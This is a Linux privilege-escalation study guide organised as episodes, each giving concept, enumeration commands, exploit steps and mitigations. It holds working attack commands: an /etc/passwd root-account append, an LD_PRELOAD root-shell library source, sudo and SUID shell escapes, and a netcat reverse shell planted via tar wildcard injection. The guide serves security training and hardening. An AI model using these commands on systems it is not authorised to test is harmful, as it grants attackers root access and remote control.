# 🐧 Linux Privilege Escalation

## Table of Contents

- [Essential Basics](#essential-basics)
- [Kernel Exploits](#kernel-exploits)
- [Service Exploits](#service-exploits)
- [Weak File Permissions](#weak-file-permissions)
- [Backup SSH Keys](#backup-ssh-keys)
- [Sudo Misconfiguration](#sudo-misconfiguration)
- [Abusing Intended Functionality](#abusing-intended-functionality)
- [PATH / LD_PRELOAD / LD_LIBRARY_PATH](#path--ld_preload--ld_library_path)
- [CronJobs File Permissions](#cronjobs-file-permissions)
- [Wildcards & Filenames](#wildcards--filenames)
- [SUID & SGID Shell Escape Sequences](#suid--sgid-shell-escape-sequences)
## Episode-01: Essential Basics

### Linux Privilege Escalation Strategy

```mermaid
flowchart TD
    A[Low-Priv Shell Obtained] --> B[System Enumeration]
    B --> C{Misconfiguration Found?}
    C -- No --> B
    C -- Yes --> D[Choose the Right Technique]
    D --> E[Exploit]
    E --> F{Root Access?}
    F -- No --> B
    F -- Yes --> G[Collect Loot + Proof]
```

**Enumeration checklist:**

| Step              | Command                                         |
| ----------------- | ----------------------------------------------- |
| Kernel/OS         | `uname -a`, `cat /etc/os-release`               |
| User/groups       | `id`, `cat /etc/passwd`, `groups`               |
| Sudo rights       | `sudo -l`                                       |
| SUID/SGID         | `find / -perm -4000 -o -perm -2000 2>/dev/null` |
| Processes/network | `ps aux`, `ss -tulpn`                           |
| Cron              | `cat /etc/crontab`, `ls -la /etc/cron.*`        |
| Writable files    | `find / -writable -type f 2>/dev/null`          |

### Mindmap

```
Linux PrivEsc
├── Kernel
│   └── Old/unpatched CVEs (Dirty COW, Dirty Pipe...)
├── Sudo / SUID / SGID
│   └── GTFOBins shell escapes
├── Cron Jobs
│   ├── Writable scripts
│   └── Wildcard injection
├── Services
│   └── Old versions, writable configs
├── Credentials
│   ├── SSH keys / backups
│   └── Passwords in config files
├── PATH / Environment
│   └── LD_PRELOAD, LD_LIBRARY_PATH
└── Groups / Containers
    ├── docker group
    ├── lxd group
    └── NFS no_root_squash
```

### Linux Privilege Escalation Tools

| Tool                              | Purpose                                                  |
| --------------------------------- | -------------------------------------------------------- |
| **linPEAS**                       | Fully automated enumeration                              |
| **LinEnum**                       | Bash-based enumeration script                            |
| **linux-exploit-suggester**       | Suggests possible CVEs from the kernel version           |
| **pspy**                          | Monitors processes and cron in real time without root    |
| **LSE (Linux Smart Enumeration)** | Level-based enumeration                                  |
| **GTFOBins** (gtfobins.github.io) | Reference for which binaries enable privilege escalation |

---

## Episode-02: Kernel Exploits

**Concept:** Old or unpatched kernels may have public local privilege escalation CVEs (for example Dirty COW, Dirty Pipe, OverlayFS bugs).

**Checking:**

```bash
uname -a
cat /etc/os-release
```

Then run `linux-exploit-suggester.sh` to list possible CVEs.

⚠️ **Warning:** Public kernel exploit PoCs can crash the system. Test them in a lab or on a snapshot first.

**Mitigation:** Apply kernel patch updates regularly.

---

## Episode-03: Service Exploits

**Concept:** Services running locally as root (web servers, databases) may be exploitable locally if they are old or vulnerable versions.

**Finding it:**

```bash
ps aux --forest
ss -tulpn
dpkg -l    # or rpm -qa
searchsploit <service-name> <version>
```

**Mitigation:** Keep services patched and do not run them with more privilege than needed.

---

## Episode-04: Weak File Permissions

**Concept:** If a file that root uses (such as `/etc/passwd`) is world-writable, you can edit it directly and become root.

**Finding it:**

```bash
find / -writable -type f 2>/dev/null | grep -Ev "^(/proc|/sys)"
```

**Exploit (if `/etc/passwd` is writable):**

```bash
openssl passwd -1 -salt hacker Pass123!
# Use the output hash:
echo 'hacker:<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

**Mitigation:** Audit system file permissions regularly.

---

## Episode-05: Backup SSH Keys

**Concept:** SSH private keys left in backups or old copies, or write access to root's `authorized_keys`, let you add your own public key and log in without a password.

**Finding it:**

```bash
find / -iname "*id_rsa*" -o -iname "authorized_keys" 2>/dev/null
ls -la ~/.ssh
```

Also check backup directories (`/var/backups`, `/opt`, `/srv`).

**Mitigation:** Keep key file permissions at `600`, and do not store sensitive files in backups.

---

## Episode-06: Sudo Misconfiguration: Shell Escape Sequences

**Concept:** `sudo -l` shows which commands you can run as root. Many commands have documented "shell escapes" in **GTFOBins**, which turn an intended restricted command into a full shell.

**Checking:**

```bash
sudo -l
```

**Common escape examples:**

```bash
sudo vim -c ':!/bin/sh'
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find . -exec /bin/sh \; -quit
sudo less /etc/hosts   # then type: !sh
```

**Mitigation:** Allow only the necessary commands in sudoers, avoid dangerous binaries listed in GTFOBins, and restrict to specific arguments where possible.

---

## Episode-07: Abusing Intended Functionality

**Concept:** Using a legitimate feature of a program or group membership in a way that unintentionally leads to privilege escalation.

**Common examples:**

| Vector               | How it works                                                 |
| -------------------- | ------------------------------------------------------------ |
| `docker` group       | `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` → root shell on the host |
| `lxd`/`lxc` group    | Create a privileged container that mounts the host filesystem |
| NFS `no_root_squash` | From a client, create a SUID binary as root on the share, then execute it on the target machine |

**Mitigation:** Keep group membership limited, and make sure NFS exports use `root_squash`.

---

## Episode-08: PATH Environment Variable: LD_PRELOAD & LD_LIBRARY_PATH

**A. PATH Hijack:** If a sudo-permitted script internally calls another binary by name only (without a full path), and sudoers has no `secure_path`:

```bash
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
sudo <vulnerable-script>
```

**B. LD_PRELOAD:** If `sudo -l` shows `env_keep+=LD_PRELOAD`:

```c
// /tmp/evil.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/evil.so /tmp/evil.c
sudo LD_PRELOAD=/tmp/evil.so <allowed-command>
```

**C. LD_LIBRARY_PATH:** If a SUID binary has a missing or custom shared library (check with `ldd`), create your own `.so` with that name and run:

```bash
sudo LD_LIBRARY_PATH=/tmp <suid-binary>
```

**Mitigation:** Always use full paths in scripts; keep `env_reset` in sudoers and limit `env_keep`.

---

## Episode-09: CronJobs File Permissions

**Concept:** If a script that root's crontab runs (or its folder) is writable, code you insert will run as root on the next execution.

**Finding it:**

```bash
cat /etc/crontab
ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly
./pspy64   # shows it in real time even when the crontab is not readable
```

**Exploit:** Add a payload to the writable script (for example `chmod +s /bin/bash` or a reverse shell), then wait for cron to trigger.

**Mitigation:** Keep cron scripts at `root:root 700` permissions.

---

## Episode-10: Wildcards & Filenames

**Concept:** If a root cron job or script uses a wildcard (`*`) to work on a writable directory, specially named files can be injected as command-line options.

**Classic tar example.** Cron runs: `tar -czf /backup/backup.tar.gz *`

```bash
cd /path/to/writable/dir
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

The `*` expands to these "filenames," which tar treats as arguments, and the checkpoint action runs `shell.sh` as root.

**Mitigation:** Avoid wildcards in privileged scripts; if needed, use `--` or run against an explicit file list.

---

## Episode-11: SUID & SGID Shell Escape Sequences

**Concept:** A binary with the SUID bit runs with its **owner's** privileges (usually root), no matter who runs it. SGID works the same way with the **group's** privileges. If the binary is listed in GTFOBins, a shell escape can give you a privileged shell.

**Finding it:**

```bash
find / -perm -4000 -type f 2>/dev/null   # SUID
find / -perm -2000 -type f 2>/dev/null   # SGID
```

**Common SUID escape examples:**

| Binary            | Command                                                     |
| ----------------- | ----------------------------------------------------------- |
| `find`            | `find . -exec /bin/sh -p \; -quit`                          |
| `vim`             | `vim -c ':!/bin/sh'`                                        |
| `python`          | `python -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| `bash` (if SUID)  | `bash -p`                                                   |
| `cp`/`awk`/`less` | Check the specific syntax on GTFOBins                       |

**Mitigation:** Remove unnecessary SUID/SGID bits (`chmod -s`) and audit them regularly.

---

## Resources for Practice

- **TryHackMe**: Windows/Linux PrivEsc rooms
- **HackTheBox**: Starting Point and retired boxes
- **GTFOBins**: gtfobins.github.io
- **LOLBAS**: lolbas-project.github.io (the Windows equivalent of GTFOBins)
- **PayloadsAllTheThings**: GitHub repository with PrivEsc checklists and scripts
